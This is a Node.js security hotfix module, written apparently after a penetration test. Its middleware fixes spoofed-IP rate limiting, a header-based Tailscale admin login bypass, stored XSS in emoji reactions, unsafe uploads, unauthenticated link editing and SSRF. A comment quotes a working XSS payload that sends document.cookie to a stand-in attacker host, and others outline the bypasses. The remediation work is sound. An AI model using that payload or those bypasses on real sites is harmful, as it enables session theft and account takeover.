'use strict';
// ============ 橘域网安全热修模块 (2026-12-20 渗透测试产出) ============
// 目标: 尽量不改原有文件, 一个 require + 若干中间件堵住 P0/P1。
// 用法见同目录 README.md / apply.sh

const path = require('path');
const crypto = require('crypto');

// ---- 1) 反代信任修正: 只有 nginx(127.0.0.1) 追加的 XFF 最后一跳可信 ----
// 原实现取 XFF 第一个值 => 攻击者自填假 IP, 登录限速形同虚设(实测 8 连错全部 200)。
function clientIpTrusted(req) {
  const sock = req.socket.remoteAddress || '';
  const isLocalProxy = sock === '127.0.0.1' || sock === '::1' || sock === '::ffff:127.0.0.1';
  if (!isLocalProxy || !proxyTrusted(req)) return sock; // 非可信代理: 只认 socket, 忽略一切伪造头
  // 经本机 nginx: X-Real-IP 由 nginx 强制覆写(proxy_set_header X-Real-IP $remote_addr),
  // 客户端无法透过 nginx 伪造它; 直连 3000 时若攻击者自带该头, 仍会被 socket 层兜住。
  const xr = req.headers['x-real-ip'];
  if (xr) {
    const v = String(xr).split(',')[0].trim();
    if (/^[0-9a-fA-F:.]+$/.test(v)) return v;
  }
  const xf = req.headers['x-forwarded-for'];
  if (xf) {
    const hops = String(xf).split(',').map(s => s.trim()).filter(Boolean);
    return hops[hops.length - 1] || sock;
  }
  return sock;
}

// ---- 1b) 代理来源验证（共享密钥）----
// 根本问题: node 收到源地址=127.0.0.1 的请求时, 无法区分它是
//   a) nginx 反代(头部可信) 还是 b) 任意本机进程/直连 3000 的攻击者
//      (头部可伪造)。https-proxy(xfwd:true) 只追加 XFF 不覆写
//   X-Real-IP, 客户端自填的 X-Real-IP 会原样透传, 就属于这种情况。
// 方案: nginx 加一行 proxy_set_header X-Proxy-Secret <密钥>, node 的
//   .env 配同一个 INVITE/限流才信任代理头; 无密钥则只认 socket。
//   未配置密钥时行为退回"信任回环头"(兼容现有部署), 推荐上线时配齐。
function proxyTrusted(req) {
  const secret = process.env.PROXY_SHARED_SECRET || '';
  if (!secret) return true; // 未启用: 维持旧语义(本机 nginx 可信)
  return String(req.headers['x-proxy-secret'] || '') === secret;
}

// ---- 1c) 启动时删除不可信来源的 X-Real-IP ----
// 仅在启用共享密钥时生效: 无密钥头的请求(直连/经 https-proxy)
// 携带的 X-Real-IP 一律作废, 回退 socket 地址。
// 必须在路由取 IP 之前执行, 故在 server.js 中紧跟 SEC 引入后 app.use。
function sanitizeUpstreamHeaders(app) {
  if (!process.env.PROXY_SHARED_SECRET) return; // 未启用则不动作(避免误删 nginx 合法头!)
  app.use((req, res, next) => {
    if (!proxyTrusted(req)) delete req.headers['x-real-ip'];
    next();
  });
}

// ---- 2) Tailscale 免密登录彻底封死 (本次 P0 根因) ----
// 根因: server.js 直接信任客户端头 Tailscale-User-Login, 而"必须来自 127.0.0.1"
//       的安全锁在 nginx 反代后恒为真 => 任何人一个 curl 即拿到超管 token。
// 策略: 默认直接 404。仅在显式开启 ENABLE_TS_LOGIN=1 且请求确实来自
//       Tailscale 网段(100.64.0.0/10)且没有经过任何 HTTP 代理时放行。
const TS_NET = /^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./;
function blockTailscaleLogin(app) {
  const enabled = process.env.ENABLE_TS_LOGIN === '1';
  const hook = (req, res, next) => {
    if (req.path !== '/api/tailscale-login') return next();
    if (!enabled) return res.status(404).json({ ok: false, msg: 'not found' });
    const real = clientIpTrusted(req);
    if (!TS_NET.test(real)) {
      console.warn('[安全] 拦截非 Tailscale 来源的免密登录尝试:', real);
      return res.status(403).json({ ok: false, msg: '拒绝非受信任来源' });
    }
    // 经过 nginx(HTTP 反代)时 Tailscale 身份头可被伪造, 一律不放行
    if (req.headers.via || req.headers['x-forwarded-proto'] || req.headers['x-real-ip']) {
      return res.status(403).json({ ok: false, msg: '反代链路下禁用免密登录' });
    }
    next();
  };
  app.use(hook);
  // 顺手把上游那个"永远为真"的自检也变成硬闸: 兜住路由内部逻辑顺序差异
  app.use((req, res, next) => {
    if (req.path === '/api/tailscale-login' && !enabled) req.tailscaleLogin = undefined;
    next();
  });
}

// ---- 3) 表情回应白名单 (P0 存储型 XSS) ----
// 根因: socket.on('toggle_reaction') 对 emoji 零校验, 原样存进 data.json 并广播;
//       前端 index.html 用 '<span onclick="toggleReaction(this, \'' + e + '\')"
//       裸拼 => 频道内所有人被触发任意 JS。实测 payload:
//       ');fetch('//evil.example/x?c='+document.cookie);//
// 这里在 socket 层之前把非法 emoji 直接丢包(对已连客户端生效需配合重启)。
function reactionKeySafe(e) {
  const s = String(e == null ? '' : e);
  if (!s || Array.from(s).length > 12) return null;                 // 长度兜底
  if (/[<>"'`\\\/|&$;=(){}\[\]+*?:!]/.test(s)) return null;         // 禁一切可拼进 HTML/JS 的字符
  if (/[\u0000-\u0020\u007f]/.test(s)) return null;                 // 控制字符
  return s;
}

// ---- 4) 静态资源安全响应头 + 上传目录去可执行化 (P1) ----
// 根因: 注册用户可上传 evil.html, 经 /uploads/ 同源返回 Content-Type: text/html
//       => 同源任意 JS, HttpOnly cookie 照样被同域脚本窃取。
function hardenStatic(app, UPLOAD_DIR) {
  app.use((req, res, next) => {
    res.setHeader('X-Content-Type-Options', 'nosniff');
    res.setHeader('X-Frame-Options', 'DENY');
    res.setHeader('Referrer-Policy', 'no-referrer');
    if (!res.getHeader('Content-Security-Policy')) {
      // script-src 里的 cdn.jsdelivr.net 是必需的: dashboard.html 从它加载 echarts.min.js
      res.setHeader('Content-Security-Policy',
        "default-src 'self'; img-src 'self' data: blob:; media-src 'self' blob:; " +
        "script-src 'self' 'unsafe-inline' https://cdn.jsdelivr.net; style-src 'self' 'unsafe-inline'; " +
        "connect-src 'self' ws: wss:; object-src 'none'; frame-ancestors 'none'; base-uri 'self'");
    }
    if (req.path.startsWith('/api/')) res.setHeader('X-Robots-Tag', 'noindex');
    next();
  });
  // uploads 强制下载 + sandbox, 必须在 express.static(public) 之前挂
  if (UPLOAD_DIR) {
    app.use('/uploads', expressLikeNoExec(UPLOAD_DIR));
  }
  app.disable('x-powered-by');
}

function expressLikeNoExec(dir) {
  const express = require('express');
  const mw = express.static(dir, { maxAge: '30d', etag: true });
  return (req, res, next) => {
    // 上传目录只允许图片/音视频/PDF/文档以附件形式下载, 绝不内联渲染
    res.setHeader('Content-Disposition', 'attachment');
    res.setHeader('Content-Security-Policy', "default-src 'none'; sandbox");
    const ext = path.extname(req.path).toLowerCase();
    const NEVER_INLINE = ['.html', '.htm', '.svg', '.xhtml', '.js', '.mjs', '.css', '.xml', '.swf'];
    if (NEVER_INLINE.includes(ext)) return res.status(403).json({ ok: false, msg: '该类型文件禁止直接访问' });
    mw(req, res, next);
  };
}

// ---- 5) /api/links 需要登录 (P1 未鉴权写/删 -> 同学被钓鱼) ----
// 实测: 不带任何凭证即可 POST 添加链接、DELETE 删除任意链接。
function gateLinks(app, tokens) {
  app.use('/api/links', (req, res, next) => {
    if (req.method === 'GET') return next();
    const tk = req.headers.authorization || req.query.token;
    if (!tokens[tk]) return res.status(401).json({ ok: false, msg: '未登录' });
    next();
  });
}

// ---- 6) 管理页服务端门禁 (P2: admin.html 此前无任何服务端校验, 直接 200) ----
function gateAdminPages(app, SUPER_PAGES, tokens, state) {
  const pages = new Set(SUPER_PAGES.concat(['/admin.html', '/links-admin.html']));
  app.use((req, res, next) => {
    if (req.method !== 'GET') return next();
    if (!pages.has(req.path)) return next();
    const tk = req.query.token || (req.cookies && req.cookies['oc_token']);
    const uname = tk && tokens[tk];
    const u = uname && state.users[uname];
    if (!u || !u.isSuperAdmin) return res.status(403).send('Forbidden: 仅超级管理员可访问');
    next();
  });
}

// ---- 7) 启动横幅不再打印管理员口令 ----
function silenceSecretPrint() {
  const orig = console.log;
  console.log = function (...args) {
    const line = args.map(a => (typeof a === 'string' ? a : '')).join(' ');
    if (/管理员口令|超级管理员口令/.test(line)) return; // pm2 logs / journalctl 会永久留存
    return orig.apply(console, args);
  };
}

// ---- 8) SSRF 补刀: 主机名也要解析后判 IP ----
// 原 assertSafeUrl 只拦"字面量内网 IP", 未拦 evil.com -> A 记录指向
// 100.100.100.200(阿里云元数据)/127.0.0.1, DNS 重绑同样可绕。
const dns = require('dns').promises;
async function assertSafeUrlAsync(raw) {
  let u;
  try { u = new URL(String(raw)); } catch { return 'URL 格式错误'; }
  if (!['http:', 'https:'].includes(u.protocol)) return '仅支持 http/https';
  const h = u.hostname.toLowerCase().replace(/^\[|\]$/g, '');
  const badIp = (ip) =>
    /^(127\.|10\.|192\.168\.|169\.254\.|0\.)/.test(ip) ||
    /^100\.(6[4-9]|[7-9]\d|1[01]\d|12[0-7])\./.test(ip) ||
    /^172\.(1[6-9]|2\d|3[01])\./.test(ip) ||
    ip === '::1' || /^(fc|fd|fe80)/i.test(ip);
  if (/^\d+\.\d+\.\d+\.\d+$/.test(h)) return badIp(h) ? '禁止访问内网地址' : null;
  if (/^[a-f0-9:]+$/.test(h) && h.includes(':')) return badIp(h) ? '禁止访问内网地址' : null;
  try {
    const recs = await dns.lookup(h, { all: true, verbatim: true });
    if (!recs.length) return '域名无法解析';
    for (const r of recs) if (badIp(r.address)) return '禁止解析到内网/元数据地址';
  } catch (e) { return '域名解析失败'; }
  return null;
}

module.exports = {
  clientIpTrusted,
  proxyTrusted,
  sanitizeUpstreamHeaders,
  blockTailscaleLogin,
  reactionKeySafe,
  hardenStatic,
  gateLinks,
  gateAdminPages,
  silenceSecretPrint,
  assertSafeUrlAsync,
};
